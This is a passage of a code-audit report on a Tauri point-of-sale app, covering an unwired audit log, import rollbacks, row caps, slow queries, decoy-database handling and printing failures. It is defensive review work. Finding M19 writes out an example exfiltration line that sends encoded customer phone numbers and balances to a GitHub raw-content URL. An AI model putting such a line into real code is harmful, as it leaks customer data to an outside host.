Replace the DELETE with a state transition (add a `reopened_at`/`status` column, or move the row to a closed-history table) so the closed figures survive, and insert a `day_close_audit` row (`action='reopen'`, `actor_user_id` from the session, `payload_json` = the pre-reopen totals, `created_at`) inside the same transaction. `cmd_admin_reopen_day` already resolves the session user for `authorize_err`, so the actor id is in hand.


### M14. The encrypted audit log is never initialized — init_audit_log has zero call sites, so every security event audit_event is documented to record is silently discarded

- **Where:** `src-tauri/src/obs/mod.rs:178`
- **Dimension:** errors
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> `grep -rn "init_audit_log" src-tauri/` returns exactly one hit: the definition at obs/mod.rs:155. Nothing in `run()` or `setup()` ever calls it, so `AUDIT_LOG` is permanently `None` and the `if let Some(...)` at line 191 never matches. `flush_audit_log` (line 199) and `verify_audit_chain` (line 209) likewise have zero call sites. `audit_event` itself is called from exactly one place in the whole backend — `src-tauri/src/commands/auth/types.rs:144`, a settings LRU-cache eviction — and from none of the eight security events its own doc comment enumerates. Concretely: a staff member's PIN is changed, or a second cashier account is created, or the duress/decoy PIN is used. Nothing is recorded in the encrypted log, and because the release log level is `Warn` (lib.rs:146) the `log::info!` fallback inside `audit_event` is filtered out too. When the owner asks "who reset Ramesh's PIN last Thursday?", `SecureLog` — 542 lines with a full hash chain, AES-GCM encryption, rotation and nine passing tests — has never written a single byte. It is fully built and entirely unwired.

**Evidence**

```
/// # Security events
///
/// - Login / unlock / lock
/// - PIN changes
/// - Recovery passphrase operations
/// - User creation / deletion
/// - Decoy provisioning
/// - Lockout triggers
pub fn audit_event(level: &str, event: &str) {
    ...
    // Write to the encrypted audit log if initialized.
    let mut guard = AUDIT_LOG.lock();
    if let Some(ref mut log) = *guard {
        if let Err(e) = log.append(level, &msg) {
```

**Suggested fix**

Call `obs::init_audit_log(app_data.join(<audit name>), audit_key)` in `setup()` once the DEK is available, call `flush_audit_log()` from the graceful-shutdown path, and add `audit_event` calls at the eight sites the doc comment lists (unlock, lock, PIN change, recovery use, user create/delete, decoy provisioning, lockout). Or, if the audit log is genuinely not wanted, delete `secure_log.rs` and `audit_event` so nobody else assumes an audit trail exists.


### M15. Correlation IDs are decorative: the frontend sends correlation_id and _cid on every invoke, and log_frontend has no such parameter — ObsGuard, cmd_begin/cmd_end and obs::frontend_log have zero call sites

- **Where:** `src-tauri/src/lib.rs:50`
- **Dimension:** errors

**Failure scenario**

> The registered command takes only `level` and `message`; serde drops the `correlation_id` key with no error, and no command reads `_cid`. `grep -rn "ObsGuard|cmd_begin|cmd_end|set_correlation_id|obs::frontend_log" src-tauri/src` finds call sites only inside obs/mod.rs itself and its own unit tests — zero production callers across ~200 commands. So `obs::correlation_id()` (line 45) always finds the thread-local `None` and mints a brand-new random ID on every single call. The one place that still prints one, `audit_event` at line 179, therefore emits a different `cid=` value for every event, which is the opposite of a correlation ID. Concretely: a cashier reports "saving the bill failed". The log contains `[IPC:ERR] cmd=cmd_create_sale cid=m4k2j1-ab3f9c-0007 ...` from the frontend, but the backend logged nothing for that command (no ObsGuard, and release level is Warn so `cmd_begin`'s `log::info!` would be filtered even if it ran). There is no shared token to join the frontend line to any backend line, and no backend line exists to join it to. The only diagnostic left is the frontend's own error text.

**Evidence**

```
#[tauri::command(rename_all = "snake_case")]
fn log_frontend(level: String, message: String) -> Result<(), String> {

// what every frontend caller actually sends, src/lib/security/tauri.ts:50-54:
    internals.invoke("log_frontend", {
      level: "error",
      message: msg,
      correlation_id: cid,
    }).catch(...)

// and the arg injected into every single command, tauri.ts:36-37:
  const cid = generateCorrelationId();
  const argsWithCid = { ...(args ?? {}), _cid: cid };
```

**Suggested fix**

Either add `correlation_id: Option<String>` to `log_frontend` and have it delegate to the already-written `obs::frontend_log(level, message, cid)`, plus wrap commands in `ObsGuard` so backend entries carry the same id — or delete `ObsGuard`, `cmd_begin`/`cmd_end`, `set_correlation_id`, `obs::frontend_log` and the `_cid` injection so the codebase stops advertising a tracing story it does not have.


### M16. One bad location/sub-location/brand cell anywhere in the file rolls back the entire import and reports no row number

- **Where:** `src-tauri/src/commands/import.rs:326`
- **Dimension:** import
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> Every other per-row failure in cmd_import_items_csv is collected into result.errors with a row number and the loop continues. These three resolvers instead use `?`, which escapes the `db.with_tx` closure. `Db::with_tx` (src-tauri/src/db/mod.rs:1774-1781) issues ROLLBACK on Err. Import an 8000-row sheet where row 4000's `primary_location` cell reads "Godown" (a location that was never created, or a typo): rows 2-3999 are already INSERTed inside the open transaction, then row 4000 returns `AppError::Validation("primary location 'Godown' does not exist")`, the whole transaction rolls back, and the caller gets a bare string with no row number and no ImportResult. The operator has lost ~4000 rows of work, is told nothing about which of 8000 rows is bad, and has no resume point — re-running replays the same failure. The same `?` escape fires from resolve_sub_location when a `sub_location` cell has no matching `position` cell (import.rs:577-581) and from resolve_brand on a derived-prefix collision (import.rs:626-630), both of which are ordinary messy-spreadsheet conditions. The UPDATE branch at import.rs:448 has the identical hazard — `tx.execute("UPDATE items SET ...")?` aborts the whole run when an existing item's row trips a CHECK (e.g. a `min_stock` of `-5`, which the importer never validates, versus schema.sql's `min_stock REAL NOT NULL DEFAULT 0 CHECK(min_stock >= 0)`), while the INSERT branch at import.rs:492-504 catches exactly that class of error per-row.

**Evidence**

```
let primary_location_id =
    resolve_primary_location(tx, primary_location_name.as_deref(), default_location_id)?;

let position = get_field(row, &hmap, &["position", "pos", "shelf"]);
let sub_location_name = get_field(row, &hmap, &["sub_location", "sub", "rack"]);
let sub_location_id = resolve_sub_location(
    tx,
    primary_location_id,
    sub_location_name.as_deref(),
    position.as_deref(),
)?;
```

**Suggested fix**

Wrap the three resolver calls (and the UPDATE at line 404-448) in the same match-and-collect pattern the INSERT branch already uses: on Err push an ImportRowError{row: row_num, message}, bump `skipped`, and `continue`, so one bad cell costs one row instead of the whole file.


### M17. The import preview's cell validation is completely inert — column defs are keyed by the annotated display name, which never matches a real file header

- **Where:** `src/components/SpreadsheetImportDialog.tsx:219`
- **Dimension:** import
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> Both call sites declare columns with the alias annotation baked into `name`: src/domain/items/CsvImportDialog.tsx:6 is `{ name: "name (or Product, Item Name, Description)", required: true }` and :20 is `{ name: "stock (or Quantity, Current Stock, Inventory)", type: "number" }`. colDefByHeader therefore keys on `"name_(or_product,_item_name,_description)"`, while the lookup at line 231 normalizes the uploaded file's header `"name"` to `"name"`. The Map lookup always misses, so `validateCell(value, undefined)` (src/lib/spreadsheet.ts:67-86) returns null for every cell — the `type: "number"` and `type: "date"` checks never execute. Likewise `requiredCols` holds the annotated strings, so `isRequiredMissing` at line 209-214 compares `"name"` against `["name (or Product, ...)"]` and is always false, and `colDef?.readonly` is always undefined. Net effect: `issueCount` (line 234) is permanently 0, so the gate `disabled={activeCount === 0 || issueCount > 0}` at line 498 never blocks, the amber required-column dots never render, and the per-cell error icons never render. Upload an 8000-row sheet where 4800 rows have a blank `name` and `retail_price` cells like "twelve hundred": the preview reports "8000 rows · 8000 to import · 0 with issues", the user clicks Import, and the result screen says 3200 created / 4800 skipped with 4800 error rows to scroll. The app's own downloaded template does not match either — downloadTemplate (src/lib/spreadsheet.ts:94) emits `name (or Product, Item Name, Description)*`, which normalizes with a trailing `*`.

**Evidence**

```
const requiredCols = columns.filter((c) => c.required).map((c) => c.name);
...
const colDefByHeader = useMemo(() => {
  const map = new Map<string, (typeof columns)[number]>();
  for (const c of columns) {
    map.set(c.name.toLowerCase().replace(/\s+/g, "_"), c);
  }
  return map;
}, [columns]);
```

**Suggested fix**

Normalize both sides through one helper that strips the parenthetical and the `*` (the Rust side already does this in header_map, src-tauri/src/commands/import.rs:114: `h.split('(').next()`), and key colDefByHeader/requiredCols on that canonical token instead of the raw display string.


### M18. The import preview recomputes an O(rows × cols²) validation matrix on every keystroke and renders every row unvirtualized

- **Where:** `src/components/SpreadsheetImportDialog.tsx:228`
- **Dimension:** import

**Failure scenario**

> `headers.indexOf(h)` is a linear scan performed inside a rows × headers double loop, making the memo O(rows × cols²) — for the 15-column items import that is 8000 × 15 × 15 ≈ 1.8M string comparisons. The memo depends on `rows`, and setCell (line 173-181) rebuilds the whole rows array with `prev.map((r) => [...r])` on every keystroke, so the full 1.8M-comparison pass plus an 8000-row array clone runs per character typed in a cell. On top of that, the preview table at line 357 maps every row into the DOM with no virtualization (`rows.map((row, ri) => ...)`), producing ~120k `<td>` nodes for an 8000-row file, each carrying its own `cn()` call and a lucide icon. The concrete outcome for the persona's 8000-row sheet: the preview takes tens of seconds to first paint and the tab is unresponsive for seconds per keystroke when the user tries to fix a cell — the review step the dialog exists for becomes unusable exactly when it matters. `headers.indexOf(h)` is also wrong for duplicate header names (common in a messy sheet): it always returns the first index, so the second column named "price" is validated against the first one's value.

**Evidence**

```
const cellErrors = useMemo(() => {
    return rows.map((row) =>
      headers.map((h) => {
        const normalized = h.toLowerCase().replace(/\s+/g, "_");
        const col = colDefByHeader.get(normalized);
        const value = row[headers.indexOf(h)] ?? "";
        return validateCell(value, col);
      }),
    );
  }, [rows, headers, colDefByHeader]);
```

**Suggested fix**

Use the map callback's index instead of `headers.indexOf(h)` (removes the cols² factor and the duplicate-header bug), and render the table body through the already-installed @tanstack/react-virtual rather than mapping all rows.


### M19. CSP connect-src allowlists github.com and *.githubusercontent.com, which the webview never contacts — the updater's HTTP happens in Rust

- **Where:** `src-tauri/tauri.conf.json:26`
- **Dimension:** ipc

**Failure scenario**

> Grepping `src/` for `fetch(`, `XMLHttpRequest`, `WebSocket` and `EventSource` returns zero real network calls (only React Query `refetch()` identifiers), and zero occurrences of the string `github`. The only updater code path is `@tauri-apps/plugin-updater`, whose compiled JS makes no HTTP request of its own — it invokes `plugin:updater|check` / `|download` and the request is issued from the Rust side, which CSP does not govern. The two github entries in `connect-src` therefore protect nothing and grant the renderer an outbound channel it otherwise would not have in an app whose stated design is local-first with no network. Concretely: a single compromised or typo-squatted transitive npm dependency in the renderer bundle can run `fetch('https://raw.githubusercontent.com/x/y/' + btoa(customerPhonesAndOutstanding))`; with these entries the request leaves the machine (the 404 response is irrelevant — the data is already in the URL), and can likewise pull attacker-authored payload text back in. With `connect-src 'self' ipc: https://ipc.localhost` alone, the CSP blocks it outright and the updater keeps working unchanged.

**Evidence**

```
// src-tauri/tauri.conf.json — app.security.csp
"csp": "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; connect-src 'self' ipc: https://ipc.localhost https://github.com https://*.githubusercontent.com; img-src 'self' data: asset: http://asset.localhost; ..."

// node_modules/@tauri-apps/plugin-updater/dist-js/index.js — every network op is an IPC call, not a fetch
invoke('plugin:updater|check'
invoke('plugin:updater|download_and_install'
invoke('plugin:updater|download'
invoke('plugin:updater|install'

// src/domain/ipc.ts:143-156 — the frontend's entire updater usage
export async function checkUpdate(): Promise<Update | null> { return check(); }
export async function downloadUpdate(update: Update, onEvent?: (progress: DownloadEvent) => void): Promise<void> { await update.download(onEvent); }
```

**Suggested fix**

Drop `https://github.com https://*.githubusercontent.com` from connect-src, leaving `connect-src 'self' ipc: https://ipc.localhost`. Verify by running an update check — it routes through Rust and is unaffected.


### M20. Re-opening a day deletes the day-close row outright, destroying the counted cash and variance that justified the re-open

- **Where:** `src-tauri/src/commands/day_close.rs:410`
- **Dimension:** money
- **Severity:** medium *(raised as high, corrected by impact review)*
- **Corroborated:** DUP-REOPEN — money + errors + time all flagged day-reopen losing the audit row

**Failure scenario**

> The row is hard-deleted and nothing is written in its place — `grep -n audit src-tauri/src/commands/day_close.rs` returns nothing, and `cmd_admin_reopen_day` (line 926-933) only authorizes and calls through. 1 Sep closes with `counted_cash 3,800,000`, `closing_cash 4,200,000`, `variance_paise -400,000` (₹4,000 short). The cashier disputes the count; the owner re-opens the day. That row — the only record that a ₹4,000 shortage was ever observed, who closed it, and what was counted — is gone. The replacement close writes whatever is entered the second time, and the re-close then passes the `existing.is_some()` guard cleanly because there is no longer a row for that `(day, location_id)`. The stated invariant "Reopen is owner-only and audited" holds only for the first half.

**Evidence**

```
/// Owner-override delete of a day_close row (E52: owner can re-open a day).
pub fn admin_reopen(db: &Db, id: i64) -> Result<bool, DayCloseError> {
    db.with_conn(|c| -> Result<bool, DayCloseError> {
        let n = c.execute("DELETE FROM day_close WHERE id = ?1", params![id])?;
        Ok(n > 0)
    })
}
```

**Suggested fix**

Soft-close instead of deleting: add a `reopened_at`/`reopened_by` pair (or a `day_close_history` row) and have `admin_reopen` stamp the existing row and exclude stamped rows from the `AlreadyClosed` uniqueness check, so the original counted_cash and variance survive the re-open.


### M21. Dashboard "top" reports return money as f64 on the wire and value sale lines gross, ignoring the discounts that were actually given

- **Where:** `src-tauri/src/commands/reports.rs:515`
- **Dimension:** money

**Failure scenario**

> Two problems in the same field. (a) `total_value` is `f64`, so money crosses the IPC boundary as a float — the same applies to `TopCustomerRow.total_value` (line 571, from `SUM(s.total)`, an integer needlessly widened) and `TopVendorRow.total_value` (line 673). The project's stated invariant is integer paise on the wire; a float here means the frontend cannot render it with `Money`/`formatRupeesFromPaise` without a lossy cast, and non-integral values reach the display path. (b) `SUM(si.qty * si.price)` is the GROSS line value: `sale_items.line_discount` is not subtracted and `sales.bill_discount` is not apportioned. A line of 10 pcs @ ₹100 carrying a ₹500 line discount contributes ₹1,000 to "top items by value" when ₹500 was billed and collected, so the item ranking and the rupee figure next to it both overstate revenue by the full discount on every discounted line — exactly the lines a paint shop discounts most.

**Evidence**

```
pub struct TopItemRow {
    pub item_id: i64,
    pub name: String,
    pub total_qty: f64,
    pub total_value: f64,
// ...line 527:
                    SUM(si.qty * si.price) AS total_value
             FROM sale_items si
```

**Suggested fix**

Type the three `total_value` fields as `i64` and cast in SQL (`CAST(SUM(...) AS INTEGER)`, as `stock_report` already does at reports.rs:203), and change the sale-line aggregate to `SUM(MAX(0, CAST(ROUND(si.qty * si.price) AS INTEGER) - si.line_discount))` so it matches `line_value` in sales/helpers.rs:177-180.


### M22. A partially-failed provisioning leaves an orphan decoy DB that makes every retry fail forever, and disable_pde — the only way out — has no caller

- **Where:** `src-tauri/src/security/pde.rs:112`
- **Dimension:** pde
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> The owner opens Settings → Plausible Deniability → Set up PDE and picks a decoy PIN that happens to equal their real owner PIN (the wizard's zod schema only checks duressPin !== decoyPin — pdeSetup.tsx:105-109 — it cannot see the real PIN). provision_decoy_db_impl has already created and seeded pkb_cache_v2.db under a fresh random DEK before reject_pin_collision rejects the PIN at pde.rs:112, so the call returns Validation with the decoy file left on disk and no keywrap rows written. The owner corrects the PIN and retries: db::Db::open(&decoy_db_path, &a_new_random_dek) now runs against an existing SQLCipher file keyed to the *previous* DEK, is_fresh_database (db/mod.rs:1297-1304) fails with SQLITE_NOTADB, and provisioning returns "decoy DB open: ...". Every subsequent attempt fails identically. get_pde_status still reports enabled=false so SystemSettings.tsx:239 keeps offering the same wizard, which can never succeed. disable_pde (pde.rs:217-228) would clear it by deleting the file, but it is registered in lib.rs:541 and in the ACL and has no frontend caller at all (no `disable_pde`/`disablePde` in src/ outside the two generated ACL tables, and no wrapper in src/lib/security/ipc.ts) — so PDE is permanently unprovisionable with no in-app remedy. The same dead-end is reachable from any failure between the Db::open at pde.rs:69 and the first upsert at pde.rs:145.

**Evidence**

```
// pde.rs:63-98 — the decoy DB file is created with a fresh random DEK FIRST
    let dek_decoy = random_dek();
    {
        let decoy_db = db::Db::open(&decoy_db_path, &dek_decoy)
            .map_err(|e| AppError::Crypto(format!("decoy DB open: {e}")))?;
        ... seed_decoy_data(conn, fake_shop_name, now)?;
    }

// pde.rs:108-112 — the collision guard runs only AFTER that, inside the loop
    for (id, role, pin) in [
        (2, PinRole::Decoy, decoy_pin),
        (3, PinRole::Duress, duress_pin),
    ] {
        reject_pin_collision(&conn, pin, role)?;
```

**Suggested fix**

Validate both PINs before touching the filesystem — move the reject_pin_collision calls (and the decoy != duress check) above the decoy DB creation — and remove any existing decoy file before creating a new one so a retry is always clean. Separately, either wire disable_pde into SystemSettings or drop the command.


### M23. disable_pde unlinks the decoy database instead of secure-deleting it, and swallows the failure

- **Where:** `src-tauri/src/security/pde.rs:226`
- **Dimension:** pde

**Failure scenario**

> Every other security-relevant deletion in this codebase goes through anti_forensic::secure_delete, which overwrites, renames to a random name, then unlinks (anti_forensic.rs:18-73) — spawn_duress_wipe uses it for the real DB and the backup envelopes. disable_pde uses a plain unlink, so the decoy database's blocks stay intact in free space and a forensic carve recovers a full SQLCipher file named nothing at all but sitting exactly where pkb_cache_v2.db was, which is itself evidence that a decoy scheme was configured and then turned off. The `.ok()` compounds it: if the file is locked (an AV scanner, a lingering handle) remove_file fails, disable_pde still returns Ok, the keywrap rows are already gone, and the decoy file is left behind permanently with no key and no UI that will ever mention it again. The function's own doc comment claims it deletes the decoy DB file.

**Evidence**

```
// pde.rs:215-228
/// Remove PDE keywrap rows (decoy + duress) and delete the decoy DB file.
#[tauri::command]
pub async fn disable_pde(state: State<'_, AppState>) -> Result<(), AppError> {
...
    keywrap::delete_by_role(&conn, PinRole::Decoy)?;
    keywrap::delete_by_role(&conn, PinRole::Duress)?;
    conn.close()?;
    let decoy_path = decoy_db_path(&db_path);
    std::fs::remove_file(&decoy_path).ok();
    Ok(())
}
```

**Suggested fix**

Use crate::security::anti_forensic::secure_delete(&decoy_path) and propagate anything other than NotFound, so the caller learns the decoy file outlived the keywrap rows. Also sweep the decoy's -wal/-shm siblings, which this path ignores entirely.


### M24. `list_items` hard-clamps limit to 500, so ReportsPage's brand breakdown attributes nearly all revenue to "Unbranded" at realistic item counts

- **Where:** `src-tauri/src/commands/items.rs:587`
- **Dimension:** perf
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> ReportsPage's mount effect calls bare `listItems()` and `listCustomers()` (ReportsPage.tsx:232-233) and uses the results purely as lookup tables: `const itemById = new Map(items.map(i => [i.id, i]))`, then `const brand = line.item_id ? itemById.get(line.item_id)?.brand : null; const key = brand || "Unbranded";`. With 20k items the map holds only the first 500 by `name COLLATE NOCASE` — items whose name sorts before roughly "B". Every sale line for the other 19,500 items misses the map, `?.brand` is `undefined`, and the line is bucketed as "Unbranded". The Sales-by-Brand card therefore shows ~97% of turnover under "Unbranded" and a handful of real brands with token amounts. There is no error, no warning — the numbers just look plausible and are wrong. `salesByCustomerType` has the identical bug via `customerById` and collapses to "Walk-in".

**Evidence**

```
    sql.push_str(" ORDER BY i.name COLLATE NOCASE");
    let limit = filter.limit.unwrap_or(500).clamp(1, 500);
    sql.push_str(&format!(" LIMIT {}", limit));
```

**Suggested fix**

Same as the previous finding — compute the brand and customer-type totals with a SQL GROUP BY joined through `items`/`customers` server-side, so no client-side lookup table (and therefore no row cap) is involved.


### M25. Bulk archive in ItemList silently archives nothing for any selected item past the first 500 and still toasts success

- **Where:** `src/domain/items/ItemList.tsx:277`
- **Dimension:** perf
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> `limit: 5000` is silently clamped to 500 by items.rs:587. `selectedIds` is component state that persists across pagination (ITEM_PAGE_SIZE = 100, and nothing clears it on page change), so an owner can page to item ~15,000, tick 12 rows, and click "Archive 12". None of those 12 ids appear in the 500-row alphabetical window `listItems` returned, `.filter()` yields an empty array, `Promise.all([])` resolves immediately, and the UI reports "Archived 12 items". The list then refetches and the 12 items are still there — the owner assumes a refresh glitch and tries again. `loadExportRows` (ItemList.tsx:305) has the same clamp: the "Export" button on a 20k-item catalogue produces a 500-row spreadsheet with no indication that 19,500 items were dropped.

**Evidence**

```
      const { listItems } = await import("./api");
      const all = await listItems({ limit: 5000 });
      await Promise.all(
        (all ?? [])
          .filter((item) => selectedIds.has(item.id))
          .map((item) => updateItem(item.id, { is_active: false }))
      );
      toast.success(`Archived ${selectedIds.size} item${selectedIds.size === 1 ? "" : "s"}`);
```

**Suggested fix**

Archive by id instead of fetching-then-filtering — `selectedIds.forEach(id => updateItem(id, {is_active:false}))` needs no list call at all. For export, page through `cmd_list_items_paged` until `rows.length < limit` (its clamp is 100/page but it has a working offset), or add a dedicated unbounded export command.


### M26. `idx_sales_date` is a partial index SQLite can never use, so every date-ranged sales query full-scans the sales table

- **Where:** `src-tauri/src/db/schema_final.sql:1220`
- **Dimension:** perf
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> SQLite only uses a partial index when it can prove the query's WHERE clause implies the index predicate. `'cancelled'` is not even a legal status — the column is `CHECK(status IN ('quotation','final','fbill'))` — so no query ever mentions it, and SQLite's prover cannot discharge `status != 'cancelled'`. I reproduced the exact table + all four sales indexes with 200k rows and ran EXPLAIN QUERY PLAN: the bare range query `SELECT * FROM sales WHERE date BETWEEN '2025-09-01' AND '2025-09-07'` plans as `SCAN sales`. `daily_sales` (src-tauri/src/commands/reports.rs:57-63, `WHERE status = 'final' AND s.date BETWEEN ?1 AND ?2`) plans as `SEARCH s USING INDEX idx_sales_kind_created (status=?)` — i.e. it walks all ~190k 'final' rows and filters on date in a loop, then a temp b-tree for GROUP BY; 177ms on a fast Mac SSD with no encryption. Adding a plain `CREATE INDEX ON sales(date)` immediately flipped the plan to `SEARCH s USING INDEX probe_full (date>? AND date<?)`. BusinessTab runs `dailySales` twice (weekSales + overviewSales, BusinessTab.tsx:80-89) on a 32-second `refetchInterval`, so on a SQLCipher DB on cheap hardware the dashboard re-scans the entire sales table several times a minute, forever.

**Evidence**

```
CREATE INDEX IF NOT EXISTS idx_sales_date ON sales(date DESC) WHERE status != 'cancelled';
```

**Suggested fix**

Drop the `WHERE status != 'cancelled'` predicate: `CREATE INDEX idx_sales_date ON sales(date)`. Since 'cancelled' is not a valid status the predicate excludes nothing anyway. `idx_sales_total ON sales(total DESC) WHERE status = 'final'` on line 1221 is fine — that predicate IS implied by `status = 'final'`.


### M27. The dashboard's Inventory tab pulls the entire stock ledger over IPC every 32 seconds to read a ~50-row aggregate it already contains

- **Where:** `src/shell/routes/dashboard/InventoryTab.tsx:54`
- **Dimension:** perf
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> `stock_report` (src-tauri/src/commands/reports.rs:161-198) returns three fields, and its `by_location` query has no LIMIT — one row per (item, location) with `qty != 0 OR reorder_level > 0`, each carrying item_id, sku_code, a concatenated brand+name string, location_id, location_name, qty and reorder_level. At 20k items across 2-3 locations that is 40-60k rows, plus `low_stock` which is a full `.cloned()` copy of the matching subset. The only consumer in this file is line 109: `const byGroup = stockReportQuery.data?.by_group ?? [];` — `by_location` and `low_stock` are never referenced. So every 32 seconds the app serializes ~10-15 MB of JSON in Rust, ships it through Tauri IPC, and `JSON.parse`s it on the UI thread, purely to read the ~50-row `by_group` aggregate the same command already computed with a SQL GROUP BY. The parse alone blocks the renderer for hundreds of milliseconds on a low-end machine, twice a minute, whenever the dashboard is left open on the counter — which is its intended use.

**Evidence**

```
  const stockReportQuery = useQuery({
    queryKey: ["dashboard", "stockReport"],
    queryFn: () => stockReport(),
    refetchInterval: STAGGER_INVENTORY,
  });
```

**Suggested fix**

Split `by_group` into its own command (the GROUP BY query at reports.rs:200-214 already stands alone) and point `stockReportQuery` at that. Leave full `stock_report` for the Reports page that actually needs the rows.


### M28. ReportsPage renders the whole unbounded stock report through DataTable, which has no virtualization and emits one <tr> per row

- **Where:** `src/pos/salesReport/ReportsPage.tsx:678`
- **Dimension:** perf
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> `DataTable` renders every row unconditionally — `data.map((row, index) => {` at src/components/ui/DataTable.tsx:134, no windowing, no cap; the wrapper is `overflow-x-auto` only. `@tanstack/react-virtual` is a dependency but `useVirtualizer` appears in exactly one file in the entire `src/` tree — `src/components/ui/DataList.tsx:11,331` — and this page does not use `DataList`. `filteredByLocation` is `stock.by_location` (unbounded, see previous finding) after a client-side filter and a `[...filtered].sort((a,b)=>a.qty-b.qty)` copy. An owner opening Reports -> Inventory with 20k items and 3 locations mounts ~50k `<tr>` with 6 `<td>` each — roughly 350k DOM nodes in one synchronous React commit. The tab freezes for tens of seconds and the renderer will likely be OOM-killed on a 4 GB counter PC. The count is even printed right above it — `All stock ({filteredByLocation.length})` — so the code knows how many rows it is about to mount.

**Evidence**

```
                  <DataTable
                    data={filteredByLocation}
                    columns={[
                      { header: "Name", cell: (r) => <span className="text-foreground">{r.name}</span> },
```

**Suggested fix**

Render this through `DataList` (which already virtualizes) instead of `DataTable`, or paginate it server-side like the other lists. The same page also `.map`s `filteredLowStock` and `filteredByGroup` into plain `<ul>`s; `filteredLowStock` is unbounded too.


### M29. `outstanding_report` runs two correlated subqueries per customer and per vendor with no LIMIT, and the dashboard refetches it every 32 seconds

- **Where:** `src-tauri/src/commands/reports.rs:255`
- **Dimension:** perf

**Failure scenario**

> The subqueries are inside an uncorrelated-from-outside derived table, so SQLite materializes the whole thing: for each of 10k customers it probes `idx_sales_customer_created` and `idx_customer_payments_customer_created`, summing across 200k sales and however many payments, then filters `WHERE outstanding > 0` afterwards — so the work is done for all 10k customers even though only the few hundred with a balance survive. The result also has no LIMIT, so every row that does survive crosses IPC. This runs on BusinessTab's 32-second `refetchInterval` (src/shell/routes/dashboard/BusinessTab.tsx:110) and again on every ReportsPage mount. Under SQLCipher each index probe decrypts pages, so a dashboard left open on the counter — the normal state — re-derives 20k index-range aggregations twice a minute while holding the DB mutex that the POS needs to save a sale.

**Evidence**

```
                     SELECT c.id, c.name, c.phone,
                            c.opening_balance_paise
                            + COALESCE((SELECT SUM(s.total - s.paid_amount) FROM sales s
                                        WHERE s.customer_id = c.id AND s.status = 'final'), 0)
                            - COALESCE((SELECT SUM(p.amount_paise) FROM customer_payments p
                                        WHERE p.customer_id = c.id), 0)
                            AS outstanding
                     FROM customers c
```

**Suggested fix**

Rewrite as two GROUP BY joins (`LEFT JOIN (SELECT customer_id, SUM(total-paid_amount) ... GROUP BY customer_id)`) so each source table is scanned once, and push the `outstanding > 0` filter plus a `LIMIT` into SQL. Raise the dashboard's refetchInterval for it, or make it refetch on mutation rather than on a timer.


### M30. Discovery masks every network printer's name to `***\***`, which the print layer then rejects as an invalid printer name

- **Where:** `src-tauri/src/commands/discover_printers.rs:150`
- **Dimension:** print
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> Shop shares one receipt printer from the back-office PC, so Windows reports it as `\\COUNTER-PC\XP-80`. Owner opens Settings → Hardware → Discover. `discover_system_printers` returns `name: "***\\***"`. The card in HardwareSettings renders literally `***\***`, the owner cannot tell which device it is, and two shared printers collapse to the same string (they also share the React key `${d.name}-${d.port_name}`). Clicking Add prefills `name: "***\\***"`; `cmd_create_printer`'s `validate()` (printers.rs:44-100) checks only that the name is non-empty, so it saves and can be set as default. Every later print then dies inside `validate_printer_name` with `invalid printer_name: ***\***` — it contains a backslash and `*` is outside the alnum/space/_/./- whitelist. Same class of failure without any masking: Windows names duplicate installs `Xprinter XP-80C (Copy 1)` and drivers ship names like `EPSON TM-T82 Receipt(Network)`; discovery returns those verbatim, `cmd_create_printer` accepts them, and `cmd_print_receipt`/`cmd_print_raw` reject them at the counter because `(` and `)` are not in the whitelist. Three layers (discover, save, print) enforce three different name policies and only the last one — the one that runs when a customer is waiting — is strict.

**Evidence**

```
// discover_printers.rs:144-154
fn mask_printer_name(name: &str) -> String {
    if name.contains('\\') || name.contains('/') {
        let parts: Vec<&str> = name.split(|c| c == '\\' || c == '/').collect();
        if parts.len() >= 2 {
            // UNC paths like \\SERVER\Printer split to ["", "", "SERVER", "Printer"]
            // Always mask both server and printer name for network paths
            return "***\\***".to_string();
        }
    }
    name.to_string()
}
// ...applied to the RETURNED name, not just to logs:
//   :240   name: mask_printer_name(&name),
```

**Suggested fix**

Carry the real printer name through discovery (mask only in `log::` output, which is the only place a share path is actually a disclosure risk), and enforce one policy in one place: move `validate_printer_name` into `printers.rs::validate()` so a name that cannot be printed to cannot be saved, and widen the whitelist to the characters Windows actually produces (parentheses, `#`, `&`, `+`) while keeping the `\ / \0 ..` rejections.


### M31. Receipt print reports success on a spooler accept; the printer-status API that would catch offline / out-of-paper is registered but has zero callers

- **Where:** `src/pos/sales/printOrDownload.ts:50`
- **Dimension:** print
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> The 80 mm roll runs out mid-shift, or the cashier knocks the USB cable loose. `print_raw` (printing.rs:328-440) calls OpenPrinterW → StartDocPrinterW → WritePrinter against the Windows **spooler**, all of which succeed and queue the job even though the device is offline or out of paper; the retry loop only fires on spooler-level failures. `cmd_print_receipt` returns Ok, `printSaleReceipt` returns `{destination:"thermal"}`, and the cashier sees a green `Receipt sent to XP-80`. No paper comes out, the customer leaves without a bill, and there is no re-print prompt because the app believes it printed. `get_printer_status` is registered in lib.rs:557, ACL'd in commands.toml:201, and mirrored into acl.ts:271 / acl.generated.ts:190 — and is never invoked anywhere in `src/` (grep for `printer_status|printerStatus` across `src/` returns only the two ACL tables).

**Evidence**

```
// src/pos/sales/printOrDownload.ts:47-52
  const result = await printSaleReceipt(sale, settings);
  if (result.destination === "pdf" && result.devPdfPath) {
    toast.success(`Receipt PDF saved: ${result.devPdfPath}`);
  } else if (result.destination === "thermal") {
    toast.success(`Receipt sent to ${settings.receiptPrinter ?? "thermal printer"}`);

// src/pos/sales/printReceipt.ts:133-134 — "thermal" is returned the instant the IPC resolves
    await ipc.printEscPosReceipt(settings.receiptPrinter, payload);
    return { destination: "thermal" };

// src-tauri/src/commands/discover_printers.rs:560-564 — the status command exists...
pub fn get_printer_status(
    state: tauri::State<'_, AppState>,
```

**Suggested fix**

